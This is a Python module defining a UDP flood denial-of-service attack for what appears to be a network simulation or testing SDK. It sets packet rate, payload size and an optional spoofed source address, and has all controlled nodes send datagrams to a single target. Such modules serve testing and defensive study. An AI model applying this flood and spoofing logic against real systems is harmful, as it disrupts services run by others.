"""UDP flood: every controlled node sends UDP datagrams to one target at a fixed rate."""

from functools import partial
from ipaddress import IPv4Address

from pydantic import BaseModel, ConfigDict, Field

from netsim.sdk import Attack, AttackContext, AttackMeta, Severity


class UdpFloodParams(BaseModel):
    model_config = ConfigDict(extra="forbid")

    target: IPv4Address
    dport: int = Field(7, ge=0, le=0xFFFF)
    rate_pps: int = Field(5000, gt=0, description="datagrams per second and controlled node")
    payload_size: int = Field(512, ge=0, le=1472)
    sport: int | None = Field(None, ge=0, le=0xFFFF, description="default: a new ephemeral port per datagram")
    src: IPv4Address | None = Field(None, description="spoofed source address")


class UdpFlood(Attack[UdpFloodParams]):
    """Exhausts the target's resources (CPU queue, links) with zero-filled UDP datagrams."""

    meta = AttackMeta(
        name="udp_flood", category="dos", description="UDP flood from all controlled nodes to one target"
    )

    def setup(self, ctx: AttackContext) -> None:
        self.sent = 0
        payload = bytes(self.params.payload_size)
        for node in ctx.controlled_nodes:
            ctx.every(1 / self.params.rate_pps, partial(self._send, ctx, node, payload))

    def _send(self, ctx: AttackContext, node: str, payload: bytes) -> None:
        p = self.params
        if ctx.send_udp(node, p.target, p.dport, payload, sport=p.sport, src=p.src):
            self.sent += 1

    def teardown(self, ctx: AttackContext) -> None:
        nodes = len(ctx.controlled_nodes)
        detail = f"{self.sent} datagrams from {nodes} node(s) to {self.params.target}:{self.params.dport}"
        ctx.finding(Severity.INFO, "UDP flood sent", detail)
